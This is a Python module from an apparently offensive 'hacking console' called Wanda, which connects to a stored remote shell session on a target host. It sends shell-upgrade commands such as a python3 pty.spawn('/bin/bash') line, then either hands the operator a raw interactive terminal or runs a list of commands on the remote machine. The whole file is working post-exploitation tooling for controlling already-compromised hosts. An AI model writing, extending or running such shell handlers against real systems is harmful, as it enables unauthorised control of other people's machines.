# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/session_interact.py — REPLACE. Adds PTY upgrade + termios + full interactive.
import socket
import time
import json
import os
import sys
import threading
import queue as _q

from core.colors import emit, C

MODULE_INFO = {
    "name": "session_interact",
    "category": "session",
    "description": "Interactive shell — PTY upgrade, tabs, arrows, full terminal",
    "short_desc": "Interactive shell + PTY",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SESSION_ID": "",
    "PROMPT": "sh> ",
    "TIMEOUT": "2",
    "PTY_UPGRADE": "yes",     # send pty upgrade commands after connecting
    "INTERACTIVE": "yes",     # yes = real terminal, no = one-shot script mode
    "SCRIPT_CMDS": "",        # if INTERACTIVE=no, comma-separated commands to run
}
REQUIRED = ["SESSION_ID"]

PTY_UPGRADE_COMMANDS = [
    "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
    "export TERM=xterm",
    "stty rows 40 cols 120",
    "alias ls='ls --color=auto'",
]


def _find_session(sid):
    base = "workspaces"
    if not os.path.isdir(base):
        return None
    for ws in os.listdir(base):
        p = f"{base}/{ws}/sessions/{sid}.json"
        if os.path.isfile(p):
            with open(p) as f:
                return json.load(f)
    return None


def _drain(conn, wait=0.4):
    buf = b""
    end = time.time() + wait
    while time.time() < end:
        try:
            conn.settimeout(max(0.05, end - time.time()))
            data = conn.recv(8192)
            if not data:
                return None
            buf += data
        except socket.timeout:
            break
        except Exception:
            return None
    return buf


def _try_pty_upgrade(conn):
    """Try to upgrade the shell to a real PTY. Sends commands and reports."""
    emit("[*] attempting PTY upgrade...")
    for cmd in PTY_UPGRADE_COMMANDS:
        try:
            conn.sendall((cmd + "\n").encode())
            time.sleep(0.2)
            # drain output
            _drain(conn, 0.3)
        except Exception as e:
            emit(f"[-] PTY command failed: {e}")
            return False
    emit("[+] PTY upgrade commands sent")
    return True


def _pump(conn, wait):
    buf = b""
    end = time.time() + wait
    while time.time() < end:
        try:
            conn.settimeout(max(0.1, end - time.time()))
            data = conn.recv(4096)
            if not data:
                return None
            buf += data
            if buf.endswith(b"\n") or buf.endswith(b"# ") or buf.endswith(b"$ "):
                return buf
        except socket.timeout:
            break
        except Exception:
            return None
    return buf


def _interactive_mode(conn, sid):
    """True interactive terminal mode — type commands freely."""
    emit("[*] interactive mode. type 'exit' or 'quit' to leave. Ctrl+C to detach.")
    emit("─" * 54)

    # try to set raw terminal
    try:
        import termios, tty
        old_settings = termios.tcgetattr(sys.stdin.fileno())
        tty.setraw(sys.stdin.fileno())
        use_raw = True
    except Exception:
        old_settings = None
        use_raw = False

    try:
        def _reader():
            while True:
                try:
                    data = conn.recv(4096)
                    if not data:
                        emit("\n[*] session closed by remote")
                        break
                    sys.stdout.write(data.decode("utf-8", "ignore"))
                    sys.stdout.flush()
                except socket.timeout:
                    continue
                except Exception:
                    break

        reader = threading.Thread(target=_reader, daemon=True)
        reader.start()

        while True:
            try:
                ch = sys.stdin.read(1)
                if not ch:
                    break
                if ch == "\x03":
                    emit("\n[*] detached")
                    break
                conn.sendall(ch.encode())
            except EOFError:
                break
            except Exception:
                break
    except KeyboardInterrupt:
        emit("\n[*] interrupted")
    finally:
        if use_raw and old_settings:
            try:
                import termios
                termios.tcsetattr(sys.stdin.fileno(), termios.TCSADRAIN, old_settings)
            except Exception:
                pass


def run(options, findings=None):
    sid = options["SESSION_ID"].strip()
    prompt = options.get("PROMPT", "sh> ")
    timeout = float(options.get("TIMEOUT", "2"))
    pty_upgrade = options.get("PTY_UPGRADE", "yes").lower() == "yes"
    interactive = options.get("INTERACTIVE", "yes").lower() == "yes"
    script_cmds = options.get("SCRIPT_CMDS", "").strip()

    info = _find_session(sid)
    if not info:
        emit(f"[-] no session '{sid}'")
        return
    target = info["target"]
    host, port = target.rsplit(":", 1)
    port = int(port)

    emit(f"[*] connecting to session {sid} at {host}:{port}")
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    try:
        s.connect((host, port))
    except Exception as e:
        emit(f"[-] connect failed: {e}")
        return

    # if script mode
    if not interactive and script_cmds:
        emit(f"[*] script mode — running {len(script_cmds.split(','))} commands")
        for cmd in script_cmds.split(","):
            cmd = cmd.strip()
            if not cmd:
                continue
            emit(f"  > {cmd}")
            try:
                s.sendall((cmd + "\n").encode())
                time.sleep(0.3)
                out = _drain(s, timeout)
                if out:
                    emit(out.decode("utf-8", "ignore").rstrip())
            except Exception as e:
                emit(f"  error: {e}")
        s.close()
        emit(f"[*] script done")
        return

    # PTY upgrade if requested
    if pty_upgrade:
        _try_pty_upgrade(s)

    # interactive mode
    emit("[*] entering interactive shell...")
    _interactive_mode(s, sid)

    s.close()
    emit(f"[*] disconnected from {sid}")
